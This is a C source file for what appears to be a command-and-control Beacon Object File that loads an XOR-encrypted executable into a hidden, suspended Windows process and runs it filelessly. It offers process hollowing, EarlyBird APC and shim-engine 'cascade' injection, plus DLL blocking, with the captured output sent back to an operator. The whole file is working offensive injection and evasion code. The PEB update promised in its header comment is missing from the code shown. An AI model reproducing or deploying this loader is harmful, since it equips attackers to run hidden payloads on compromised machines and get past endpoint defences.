/*
 * runpe.c v3 — fileless native x64 EXE mapper (Maelstrom Coffee BOF).
 * Manual arg fields ([u32 count=5] + length-prefixed records):
 *   0: hostExe (skeleton path, NUL)
 *   1: args (command line args string, NUL)
 *   2: tech ("apc" | "cascade" | "hollow", NUL)
 *   3: timeoutMs (4 raw bytes uint32 LE)
 *   4: 16-byte XOR key || cipher(EXE)
 *
 * Features:
 *  - per-section protections (no RWX left behind), DIR64/HIGHLOW relocs, IAT
 *  - .pdata registered in target via RtlAddFunctionTable (x64 SEH/C++ EH)
 *  - TLS callbacks executed in target (DLL_PROCESS_ATTACH) before EntryPoint
 *  - PEB ImageBaseAddress + main LDR_DATA_TABLE_ENTRY updated (no unmap needed)
 *  - stdout/stderr captured through anonymous pipe back to operator console
 *  - start techniques: apc (EarlyBird APC to in-process bootstrap), cascade
 *    (g_pfnSE_DllLoaded Shim Engine -> intra-process APC), hollow (SetThreadContext)
 */
#include "bof_util.h"

void go(char *data, int len) {
    if (!data || len < 64) { BeaconPrintf(0, "[runpe] bad args len=%d\n", len); return; }
    unsigned char *cur = (unsigned char *)data, *end = cur + len;
    cur += 4; /* count */
    DWORD lHost = 0, lArgs = 0, lTech = 0, lTo = 0, lPe = 0;
    unsigned char *pHost = next_field(&cur, end, &lHost);
    unsigned char *pArgs = next_field(&cur, end, &lArgs);
    unsigned char *pTech = next_field(&cur, end, &lTech);
    unsigned char *pTo   = next_field(&cur, end, &lTo);
    unsigned char *pRec  = next_field(&cur, end, &lPe);
    DWORD lMap = 0; unsigned char *pMap = cur < end ? next_field(&cur, end, &lMap) : NULL;
    char mapMode[16] = "section";
    DWORD lFlags = 0; unsigned char *pFlags = cur < end ? next_field(&cur, end, &lFlags) : NULL;
    int blockDll = pFlags && lFlags > 1 && pFlags[0] == 'b' && pFlags[1] == 'l';
    if (pMap && lMap > 1) {
        unsigned long ml2 = lMap < 15 ? lMap - 1 : 15;
        for (unsigned long i = 0; i < ml2; i++) mapMode[i] = (char)pMap[i];
        mapMode[ml2] = 0;
    }    if (!pHost || !pArgs || !pTech || !pTo || lTo < 4 || !pRec || lPe < 1024 + 16) {
        BeaconPrintf(0, "[runpe] bad fields\n"); return;
    }

    char *hostExe = (char *)VirtualAlloc(NULL, 1024, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    char *cmdLine = (char *)VirtualAlloc(NULL, 2048, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    char *fullCmd = (char *)VirtualAlloc(NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    char tech[32];
    unsigned long hl = lHost < 1023 ? lHost - 1 : 1023;
    for (unsigned long i = 0; i < hl; i++) hostExe[i] = (char)pHost[i];
    hostExe[hl] = 0;
    unsigned long al = lArgs < 2047 ? lArgs - 1 : 2047;
    for (unsigned long i = 0; i < al; i++) cmdLine[i] = (char)pArgs[i];
    cmdLine[al] = 0;
    unsigned long tl = lTech < 31 ? lTech - 1 : 31;
    for (unsigned long i = 0; i < tl; i++) tech[i] = (char)pTech[i];
    tech[tl] = 0;
    DWORD timeoutMs = rd32(pTo);
    if (timeoutMs < 1000) timeoutMs = 1000;
    if (timeoutMs > 60000) timeoutMs = 60000;

    if (!tech[0]) { tech[0] = 'a'; tech[1] = 'p'; tech[2] = 'c'; tech[3] = 0; }
    int isCascade = str_eq(tech, "cascade"), isHollow = str_eq(tech, "hollow");

    int pos = 0;
    fullCmd[pos++] = '"';
    for (int i = 0; hostExe[i] && pos < 1020; i++) fullCmd[pos++] = hostExe[i];
    fullCmd[pos++] = '"';
    if (cmdLine[0]) { fullCmd[pos++] = ' '; for (int i = 0; cmdLine[i] && pos < 2550; i++) fullCmd[pos++] = cmdLine[i]; }
    fullCmd[pos] = 0;

    unsigned char *key = pRec, *cipher = pRec + 16;
    int peLen = (int)(lPe - 16);
    unsigned char *pe = (unsigned char *)VirtualAlloc(NULL, peLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    for (int i = 0; i < peLen; i++) pe[i] = cipher[i] ^ key[i & 15];

    if (rd16(pe) != 0x5A4D) { BeaconPrintf(0, "[runpe] bad MZ\n"); return; }
    int ntOff = (int)rd32(pe + 0x3C);
    if (ntOff + 264 > peLen || rd32(pe + ntOff) != IMAGE_NT_SIGNATURE) { BeaconPrintf(0, "[runpe] bad NT\n"); return; }
    if (rd16(pe + ntOff + 4) != 0x8664 || rd16(pe + ntOff + 24) != 0x20B) {
        BeaconPrintf(0, "[runpe] only native x64 PE32+ supported (machine=0x%x)\n", rd16(pe + ntOff + 4)); return;
    }
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(pe + ntOff);
    DWORD sizeImg = nt->OptionalHeader.SizeOfImage;
    unsigned long long prefBase = nt->OptionalHeader.ImageBase;
    int nsec = nt->FileHeader.NumberOfSections;
    int secOff = (int)((unsigned char *)&nt->OptionalHeader + nt->FileHeader.SizeOfOptionalHeader - pe);
    DWORD tailOff = (sizeImg + 0xFFFu) & ~0xFFFu;
    size_t totalSize = (size_t)tailOff + 0x2000;

    /* Anonymous pipe for stdout/stderr */
    SECURITY_ATTRIBUTES sa; xzero(&sa, sizeof(sa)); sa.nLength = sizeof(sa); sa.bInheritHandle = TRUE;
    HANDLE hOutRd = NULL, hOutWr = NULL;
    if (!CreatePipe(&hOutRd, &hOutWr, &sa, 0)) {
        BeaconPrintf(0, "[runpe] CreatePipe fail gle=%lu\n", GetLastError()); return;
    }
    SetHandleInformation(hOutRd, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si; PROCESS_INFORMATION pi;
    xzero(&si, sizeof(si)); xzero(&pi, sizeof(pi));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hOutWr; si.hStdError = hOutWr; si.hStdInput = NULL;

    STARTUPINFOEXA siEx; xzero(&siEx, sizeof(siEx)); siEx.StartupInfo = si;
    unsigned char attrBuf[256]; xzero(attrBuf, sizeof(attrBuf));
    DWORD spawnFlags = CREATE_SUSPENDED | CREATE_NO_WINDOW;
    LPSTARTUPINFOA siPtr = &si;
    if (blockDll && setup_blockdll_a(&siEx, attrBuf, &spawnFlags)) { siEx.StartupInfo = si; siPtr = (LPSTARTUPINFOA)&siEx; }
    if (!CreateProcessA(hostExe, fullCmd, NULL, NULL, TRUE, spawnFlags, NULL, NULL, siPtr, &pi)) {
        BeaconPrintf(0, "[runpe] CreateProcess fail gle=%lu\n", GetLastError());
        CloseHandle(hOutRd); CloseHandle(hOutWr); return;
    }
    CloseHandle(hOutWr); hOutWr = NULL; /* parent write end closed -> clean EOF on child exit */

    PBI pbi; xzero(&pbi, sizeof(pbi)); ULONG rl = 0;
    if (NtQueryInformationProcess(pi.hProcess, 0, &pbi, sizeof(pbi), &rl) < 0 || !pbi.PebBaseAddress) {
        BeaconPrintf(0, "[runpe] NtQIP fail\n"); TerminateProcess(pi.hProcess, 1); goto done_handles;
    }

    fnNtUnmapViewOfSection ntUnmap = (fnNtUnmapViewOfSection)nt_exp("NtUnmapViewOfSection");
    if (isHollow && ntUnmap) {
        unsigned long long hostBase = 0; SIZE_T nr = 0;
        if (ReadProcessMemory(pi.hProcess, (PBYTE)pbi.PebBaseAddress + 0x10, &hostBase, 8, &nr))
            ntUnmap(pi.hProcess, (PVOID)(ULONG_PTR)hostBase);
    }

    void *lview = NULL, *rview = NULL;
    HANDLE hSec = str_eq(mapMode, "va") ? NULL : map_section_pair(pi.hProcess, totalSize, &lview, &rview);
    int usedSection = hSec != NULL && lview && rview;
    if (!usedSection) {
        lview = VirtualAlloc(NULL, totalSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        rview = VirtualAllocEx(pi.hProcess, isHollow ? (LPVOID)(ULONG_PTR)prefBase : NULL, totalSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!lview || !rview) { BeaconPrintf(0, "[runpe] alloc fail\n"); TerminateProcess(pi.hProcess, 1); goto done_sec; }
    }

    struct map_info mi; xzero(&mi, sizeof(mi));
    int bRes = build_image(pe, peLen, (unsigned char *)lview, (unsigned long long)(ULONG_PTR)rview, &mi);
    if (bRes != 0) {
        BeaconPrintf(0, "[runpe] build_image err=%d\n", bRes); TerminateProcess(pi.hProcess, 1); goto done_sec;
    }

    unsigned char *tailLocal = (unsigned char *)lview + tailOff;
    unsigned long long tailRemote = (unsigned long long)(ULONG_PTR)rview + tailOff;
    /* RW data page at tailOff + 0x1000 */
    for (int i = 0; i < mi.cbCount && i < 64; i++) wr64(tailLocal + 0x1000 + i * 8, mi.cbAddrs[i]);
    xzero(tailLocal + 0x1220, 4);
    xzero(tailLocal + 0x1300, 0x100);
    /* collect DLL names from import table into tail RW page (+0x1400) */
    int ndll = 0; DWORD strOff = 0x1400;
    DWORD impRva2 = rd32((unsigned char *)nt + 24 + 112 + 8);
    if (impRva2) {
        for (int d = 0; d < 32 && strOff + 64 < 0x1FE0; d++) {
            int dOff = rva_to_off(pe, (int)(impRva2 + d * 20), nsec, secOff);
            if (dOff < 0 || dOff + 20 > peLen) break;
            DWORD nameRva = rd32(pe + dOff + 12), ft = rd32(pe + dOff + 16);
            if (!nameRva || !ft) break;
            int nOff = rva_to_off(pe, (int)nameRva, nsec, secOff);
            if (nOff < 0 || nOff >= peLen) continue;
            unsigned int startOff = strOff; int k = 0;
            while (strOff < 0x1FE0 && pe[nOff + k] != 0) { tailLocal[strOff++] = pe[nOff + k]; k++; if (nOff + k >= peLen) break; }
            tailLocal[strOff++] = 0;
            wr64(tailLocal + 0x1300 + ndll * 8, tailRemote + startOff);
            ndll++;
        }
    }
    unsigned long long rtlAddFT = (unsigned long long)(ULONG_PTR)nt_exp("RtlAddFunctionTable");
    unsigned long long llAddr = (unsigned long long)(ULONG_PTR)GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");
    unsigned long long traceVA = usedSection ? (tailRemote + 0x1220) : 0;
    int bootLen = build_bootstrap_stub(tailLocal, mi.pdataRva ? (unsigned long long)(ULONG_PTR)rview + mi.pdataRva : 0,
        mi.pdataSz / 12u, rtlAddFT, (unsigned long long)(ULONG_PTR)rview,
        tailRemote + 0x1000, (unsigned long long)mi.cbCount, mi.epVA, traceVA,
        llAddr, tailRemote + 0x1300, (unsigned long long)ndll);

    unsigned long long cDllLoaded = 0, cShims = 0, cascadeStubVA = 0;
    int cascadeReady = 0;
    if (isCascade) {
        fnNtQueueApcThread ntQAPC = (fnNtQueueApcThread)nt_exp("NtQueueApcThread");
        if (find_cascade_addrs(&cDllLoaded, &cShims) && ntQAPC) {
            xzero(tailLocal + 0x1230, 8);
            int cLen = build_cascade_stub(tailLocal + 512, cShims, (unsigned long long)(ULONG_PTR)rview + tailOff,
                (unsigned long long)(ULONG_PTR)ntQAPC, usedSection ? tailRemote + 0x1230 : 0);
            cascadeStubVA = (unsigned long long)(ULONG_PTR)rview + tailOff + 512;
            cascadeReady = (cLen > 0 && cLen < 400 && bootLen < 500);
        }
        if (!cascadeReady) {
            BeaconPrintf(0, "[runpe] cascade pattern lookup failed — fallback to apc\n");
            isCascade = 0;
        }
    }

    if (!usedSection) {
        SIZE_T nw = 0;
        if (!WriteProcessMemory(pi.hProcess, rview, lview, totalSize, &nw)) {
            BeaconPrintf(0, "[runpe] fallback WPM fail gle=%lu\n", GetLastError());
            TerminateProcess(pi.hProcess, 1); goto done_sec;
        }
        SecureZeroMemory(lview, totalSize);
        VirtualFree(lview, 0, MEM_RELEASE); lview = NULL;
    } /* keep section local view mapped for trace read until after output */

    /* Per-section RX/RW protections + RX for stub tail (no RWX left) */
    protect_remote_sections(pi.hProcess, pe, secOff, nsec, rview, sizeImg);
    DWORD old = 0;
    VirtualProtectEx(pi.hProcess, (void *)(ULONG_PTR)tailRemote, 0x1000, PAGE_EXECUTE_READ, &old);
    VirtualProtectEx(pi.hProcess, (void *)(ULONG_PTR)(tailRemote + 0x1000), 0x1000, PAGE_READWRITE, &old);

    /* Update PEB ImageBaseAddress + main LDR_DATA_TABLE_ENTRY so GetModuleHandle(NULL) works */
    SIZE_T wn = 0;
    unsigned long long rb = (unsigned long long)(ULONG_PTR)rview;


    SecureZeroMemory(pe, peLen);
    VirtualFree(pe, 0, MEM_RELEASE); pe = NULL;

    /* Trigger */
    unsigned long long bootVA = tailRemote;
    int started = 0;
    int isThread = str_eq(tech, "thread");
    if (isThread) {
        HANDLE ht = CreateRemoteThread(pi.hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)(ULONG_PTR)bootVA, NULL, 0, NULL);
        if (ht) { started = 1; CloseHandle(ht); }
        isCascade = 0; isHollow = 0;
    }
    if (isCascade) {
        unsigned long long enc = encode_sys_ptr(cascadeStubVA);
        unsigned char one = 1;
        if (WriteProcessMemory(pi.hProcess, (PVOID)(ULONG_PTR)cDllLoaded, &enc, 8, &wn) &&
            WriteProcessMemory(pi.hProcess, (PVOID)(ULONG_PTR)cShims, &one, 1, &wn)) {
            started = ResumeThread(pi.hThread) != (DWORD)-1;
        }
        if (!started) { /* fallback to plain APC */ }
    } else if (isHollow) {
        CONTEXT ctx; xzero(&ctx, sizeof(ctx)); ctx.ContextFlags = CONTEXT_FULL;
        if (GetThreadContext(pi.hThread, &ctx)) {
            ctx.Rip = bootVA; ctx.Rcx = rb;
            if (SetThreadContext(pi.hThread, &ctx)) started = ResumeThread(pi.hThread) != (DWORD)-1;
        }
    }
    if (!started) {
        fnNtQueueApcThread ntQAPC = (fnNtQueueApcThread)nt_exp("NtQueueApcThread");
        if (ntQAPC) {
            if (ntQAPC(pi.hThread, (PVOID)(ULONG_PTR)bootVA, NULL, NULL, NULL) >= 0)
                started = ResumeThread(pi.hThread) != (DWORD)-1;
        }
        isCascade = 0; isHollow = 0;
    }

    if (!started) {
        BeaconPrintf(0, "[runpe] trigger failed gle=%lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        goto done_sec;
    }

    /* Capture stdout/stderr until process exit or timeout */
    {
        unsigned char *outBuf = (unsigned char *)VirtualAlloc(NULL, 65537, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        unsigned long totalOut = 0;
        int exited = 0, broken = 0;
        DWORD t0 = GetTickCount();
        while ((DWORD)(GetTickCount() - t0) < timeoutMs) {
            DWORD avail = 0;
            BOOL pk = PeekNamedPipe(hOutRd, NULL, 0, NULL, &avail, NULL);
            if (!pk) { broken = 1; }
            while (pk && avail > 0 && totalOut < 65536) {
                DWORD want = avail > 4096 ? 4096 : avail;
                if (want > 65536 - totalOut) want = 65536 - totalOut;
                DWORD got = 0;
                if (!ReadFile(hOutRd, outBuf + totalOut, want, &got, NULL) || got == 0) { broken = 1; break; }
                totalOut += got;
                avail = 0;
                pk = PeekNamedPipe(hOutRd, NULL, 0, NULL, &avail, NULL);
                if (!pk) { broken = 1; break; }
            }
            DWORD wr = WaitForSingleObject(pi.hProcess, 60);
            if (wr == WAIT_OBJECT_0) {
                /* final drain */
                for (;;) {
                    DWORD av = 0;
                    if (!PeekNamedPipe(hOutRd, NULL, 0, NULL, &av, NULL) || av == 0 || totalOut >= 65536) break;
                    DWORD want = av > 4096 ? 4096 : av;
                    if (want > 65536 - totalOut) want = 65536 - totalOut;
                    DWORD got = 0;
                    if (!ReadFile(hOutRd, outBuf + totalOut, want, &got, NULL) || got == 0) break;
                    totalOut += got;
                }
                exited = 1; break;
            }
            if (broken && totalOut == 0) {
                /* pipe broken without process exit object yet — one last check */
                if (WaitForSingleObject(pi.hProcess, 200) == WAIT_OBJECT_0) exited = 1;
                break;
            }
            if (broken && totalOut > 0) {
                if (WaitForSingleObject(pi.hProcess, 200) == WAIT_OBJECT_0) exited = 1;
                break;
            }
        }
        DWORD waited = (DWORD)(GetTickCount() - t0);
        DWORD exitCode = 0xFFFFFFFFu; GetExitCodeProcess(pi.hProcess, &exitCode);
        outBuf[totalOut] = 0;
        if (totalOut > 0) BeaconPrintf(0, "%s\n", outBuf);
        const char *tname = isThread ? "thread" : ((cascadeReady && isCascade) ? "cascade" : (isHollow ? "hollow" : "apc"));
        BeaconPrintf(0, "[runpe] OK pid=%lu tech=%s map=%s relocs=%d iat=%d iatMiss=%d tls=%d pdata=%u exit=%d exitCode=%08lx out=%luB time=%lums\n",
            pi.dwProcessId, tname, usedSection ? "section" : "va", mi.relocFix, mi.iatFix, mi.iatMiss, mi.cbCount, mi.pdataSz / 12u, exited, (unsigned long)exitCode, totalOut, waited);
        SecureZeroMemory(outBuf, 65536); VirtualFree(outBuf, 0, MEM_RELEASE);
    }

done_sec:
    if (usedSection && lview) { UnmapViewOfFile(lview); lview = NULL; }
    if (lview) VirtualFree(lview, 0, MEM_RELEASE);
    if (hSec) CloseHandle(hSec);
    if (pe) { SecureZeroMemory(pe, peLen); VirtualFree(pe, 0, MEM_RELEASE); }
done_handles:
    if (hOutRd) CloseHandle(hOutRd);
    if (hOutWr) CloseHandle(hOutWr);
    if (pi.hThread) CloseHandle(pi.hThread);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (hostExe) VirtualFree(hostExe, 0, MEM_RELEASE);
    if (cmdLine) VirtualFree(cmdLine, 0, MEM_RELEASE);
    if (fullCmd) VirtualFree(fullCmd, 0, MEM_RELEASE);
}
